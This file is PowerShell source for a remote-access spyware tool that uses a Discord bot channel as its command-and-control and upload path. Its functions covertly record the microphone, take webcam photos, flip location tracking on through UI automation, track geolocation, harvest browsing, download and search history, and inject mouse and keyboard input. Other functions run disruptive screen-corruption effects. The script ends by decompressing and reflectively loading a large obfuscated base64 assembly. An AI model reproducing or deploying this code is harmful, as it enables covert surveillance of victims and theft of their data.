<#
Info Collection

spy-mic -t (duration in seconds)

allows you to record using the microphone

spy-cam -num (device number)

this can snap a photo when provided a device number (this info can be retrieved via spy-getcam)

spy-getcam (no args)

retrieves basic info about the camera available on the device

location-get -address (+/-)

will get precise coordinates of the device if location tracking is enabled, or a home address if using the -address switch

location-enable (no args)

uses .net ui automation to quickly enable location tracking

spy-browsinghistory (no args)

gets browsing history

spy-downloadhistory (no args)

gets download history 

spy-searchhistory (no args)

gets search history
#>

<#
Automation

auto-movcur -x (x coordinate) -y (y coordinate)

moves the mouse to a certain position

auto-getcur (no args)

gets the cursor position

auto-click (no args)

performs a left click

auto-rclick (no args)

performs a right click

auto-keybd -keys (keys to be typed)

sends keyboard input

auto-msg -m (message to be displayed) -t (title of the message box) -f(= 0) (flags)

displays a message box with a certain message
#>

<#
GDI

gdi-end (no args)

gdi-melt (no args)

gdi-flash (no args)

gdi-tunnel (no args)

gdi-stretch (no args)

gdi-blackout (no args)
#>

$token = ""
$svrid = ""
$mguid = gpv "HKLM:\SOFTWARE\Microsoft\Cryptography" "MachineGUID"
$wc = [Net.WebClient]::new()
$wc.Headers.Add("Authorization", "Bot $token")
$cid = (($wc.DownloadString("https://discord.com/api/v10/guilds/$svrid/channels") | ConvertFrom-Json) | ? {$_.name -eq "${mguid}_cl"}).id
Add-Type -A System.Device, UIAutomationClient, UIAutomationTypes
Add-Type 'using System;using System.Runtime.InteropServices;public class win {[DllImport("user32.dll")]public static extern void mouse_event(uint dwFlags,uint dx,uint dy,uint dwData,UIntPtr dwExtraInfo);[DllImport("user32.dll")]public static extern bool SetCursorPos(int x, int y);[DllImport("user32.dll")]public static extern bool GetCursorPos([In] [Out] int[] x);[DllImport("winmm.dll")]public static extern int mciSendString(string command, System.Text.StringBuilder buffer, int bufferSize, IntPtr hwndCallback);}'

function upload($file) {
	$g = [Guid]::NewGuid().ToString()
	$header = [Text.Encoding]::UTF8.GetBytes("--$g`nContent-Disposition: form-data; name='files[0]'; filename='$file'`nContent-Type: application/octet-stream`n`n")
	$end = [Text.Encoding]::UTF8.GetBytes("`n--$g`n")
	$body = $header + [IO.File]::ReadAllBytes("$pwd\$file") + $end
	$wc.Headers.Add("Content-Type", "multipart/form-data; boundary=$g")
	$wc.UploadData("https://discord.com/api/v10/channels/$cid/messages","POST",$body)
}
function spy-mic([int]$t) {
	$g=new-guid
	[win]::mciSendString("open new Type waveaudio Alias recsound", $null, 120, [IntPtr]::Zero)
	$r=[win]::mciSendString("record recsound", $null, 0, [IntPtr]::Zero)
	if ($r -ne 0){
		return "mic access disabled"
	}
	sleep $t
	[win]::mciSendString("save recsound mic.wav", $null, 0, [IntPtr]::Zero)
	[win]::mciSendString("close recsound", $null, 0, [IntPtr]::Zero)
	upload "mic.wav"
	ri "mic.wav"
}

$global:screen = [Windows.Automation.AutomationElement]::RootElement.Current.BoundingRectangle
$global:wshell = New-Object -c WScript.Shell
function auto-movecur($x = (Get-Random $screen.Width),$y = (Get-Random $screen.Height)) {
	[win]::SetCursorPos($x, $y)
}
function auto-getcur {
	$f = [int[]]::new(2)
	[win]::GetCursorPos($f)
	return [Windows.Point]::new($f[0],$f[1])
}
function auto-click {
	[win]::mouse_event(2, 0, 0, 0, [UIntPtr]::Zero)
	[win]::mouse_event(4, 0, 0, 0, [UIntPtr]::Zero)
}
function auto-rclick {
	[win]::mouse_event(8, 0, 0, 0, [UIntPtr]::Zero)
	[win]::mouse_event(16, 0, 0, 0, [UIntPtr]::Zero)
}
function auto-keybd($keys) {
	$global:wshell.SendKeys($keys)
}
function auto-msg($m,$t,$f=0) {
	$global:wshell.PopUp($m,0,$t,$f)
}

Add-Type 'using System;using System.Runtime.InteropServices;public class GDI {[DllImport("user32.dll")]public static extern IntPtr GetDC(IntPtr hWnd);[DllImport("user32.dll")]public static extern void ReleaseDC(IntPtr hWnd, IntPtr hDC);[DllImport("gdi32.dll")]public static extern bool BitBlt(IntPtr hdcDest, int nXDest, int nYDest, int nWidth, int nHeight, IntPtr hdcSrc, int nXSrc, int nYSrc, uint dwRop);[DllImport("gdi32.dll")]public static extern bool StretchBlt(IntPtr hdcDest, int nXOriginDest, int nYOriginDest, int nWidthDest, int nHeightDest, IntPtr hdcSrc, int nXOriginSrc, int nYOriginSrc, int nWidthSrc, int nHeightSrc, uint dwRop);}'
function gdi-end {
	$gdi.Stop()
}
function gdi-melt {
	$global:gdi = [powershell]::Create()
	$null = $gdi.AddScript({
		param($s, $screen)
		$hdc = [GDI]::GetDC([IntPtr]::Zero)
		while ($true) {
			$x = Get-Random ($screen.Width + 1)
			$null = [GDI]::BitBlt($hdc, $x, 1, 25, $screen.Height, $hdc, $x, 0, 0xCC0020)
		}
		[GDI]::ReleaseDC([IntPtr]::Zero, $hdc)
	}).AddArgument($s).AddArgument($screen)
	$null = $gdi.BeginInvoke()
}
function gdi-flash {
	$global:gdi = [powershell]::Create()
	$null = $gdi.AddScript({
		param($s, $screen)
		$hdc = [GDI]::GetDC([IntPtr]::Zero)
		while ($true) {
			$null = [GDI]::BitBlt($hdc, 0, 0, $screen.Width, $screen.Height, $hdc, 0, 0, 0x330008)
		}
		[GDI]::ReleaseDC([IntPtr]::Zero, $hdc)
	}).AddArgument($s).AddArgument($screen)
	$null = $gdi.BeginInvoke()
}
function gdi-tunnel {
	$global:gdi = [powershell]::Create()
	$null = $gdi.AddScript({
		param($s, $screen)
		$size = 100
		$hdc = [GDI]::GetDC([IntPtr]::Zero)
		while ($true) {
			$w = $screen.Width
			$h = $screen.Height
			$null = [GDI]::StretchBlt($hdc, $size / 2, $size / 2, $w - $size, $h - $size, $hdc, 0, 0, $w, $h, 0xCC0020)
		}
		[GDI]::ReleaseDC([IntPtr]::Zero, $hdc)
	}).AddArgument($s).AddArgument($screen)
	$null = $gdi.BeginInvoke()
}
function gdi-stretch {
	$global:gdi = [powershell]::Create()
	$null = $gdi.AddScript({
		param($s, $screen)
		$hdc = [GDI]::GetDC([IntPtr]::Zero)
		while ($true) {
			$w = $screen.Width
			$h = $screen.Height
			$null = [GDI]::StretchBlt($hdc, -20, 0, $w + 40, $h, $hdc, 0, 0, $w, $h, 0xCC0020);
		}
		[GDI]::ReleaseDC([IntPtr]::Zero, $hdc)
	}).AddArgument($s).AddArgument($screen)
	$null = $gdi.BeginInvoke()
}
function gdi-blackout {
	$global:gdi = [powershell]::Create()
	$null = $gdi.AddScript({
		param($s, $screen)
		$hdc = [GDI]::GetDC([IntPtr]::Zero)
		while ($true) {
			$null = [GDI]::BitBlt($hdc, (Get-Random (1..10)) % 2, (Get-Random (1..10)) % 2, $screen.Width, $screen.Height, $hdc, (Get-Random (1..1000)) % 2, (Get-Random (1..1000)) % 2, 0x880006)
		}
		[GDI]::ReleaseDC([IntPtr]::Zero, $hdc)
	}).AddArgument($s).AddArgument($screen)
	$null = $gdi.BeginInvoke()
}
function getelementbyid($a) {
	$condition = [Windows.Automation.PropertyCondition]::new([Windows.Automation.AutomationElement]::AutomationIdProperty,$a)
	$global:element = $settings.FindFirst(4,$condition)
}
function getelementbyname($a) {
	$condition = [Windows.Automation.PropertyCondition]::new([Windows.Automation.AutomationElement]::NameProperty,$a)
	$global:element = $settings.FindFirst(4,$condition)
}
function location-enable {
	saps "ms-settings:privacy-location"
	sleep -m 500
	$windows = [Windows.Automation.AutomationElement]::RootElement.FindAll(2,[Windows.Automation.Condition]::TrueCondition)
	$settings = $windows | ? {$_.Current.Name -eq "Settings"}
	$disabled_all = (gp "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location").Value -eq "Deny"
	$disabled_app = (gp "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location").Value -eq "Deny"
	$disabled_dsk = (gp "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\CapabilityAccessManager\ConsentStore\location\NonPackaged").Value -eq "Deny"

	if ($disabled_all) {
		getelementbyid "SystemSettings_CapabilityAccess_Location_SystemGlobal_ToggleSwitch"
		$r = $element.Current.BoundingRectangle
		auto-movecur ($r.x+$r.width/2) ($r.y+$r.height/2)
		auto-click
	}
	if ($disabled_app) {
		getelementbyid "SystemSettings_CapabilityAccess_Location_UserGlobal_ToggleSwitch"
		$element.GetCurrentPattern([Windows.Automation.TogglePattern]::Pattern).toggle()
	}
	if ($disabled_dsk) {
		getelementbyid "SystemSettings_CapabilityAccess_Location_ClassicGlobal_ToggleSwitch"
		$element.GetCurrentPattern([Windows.Automation.TogglePattern]::Pattern).toggle()
	}
	auto-keybd "%{F4}"
}
function location-get([switch]$address) {
	$watcher = [Device.Location.GeoCoordinateWatcher]::new()
	$watcher.Start()
	do {$loc=$watcher.Position.Location} while ($loc.IsUnknown)
	$global:lat,$global:lon=$loc.Latitude,$loc.Longitude
	if ($address) {
		$global:addr=irm "https://nominatim.openstreetmap.org/reverse?lat=$lat&lon=$lon&format=json"
		return $addr
	}
	else {
		return $lat, $lon
	}
}

function load($asm) {
	$ms = [IO.MemoryStream]::new()
	([IO.Compression.DeflateStream]::new([IO.MemoryStream]::new([Convert]::FromBase64String($asm)),[IO.Compression.CompressionMode]::Decompress)).CopyTo($ms)
	[Reflection.Assembly]::Load($ms.toarray())
}
load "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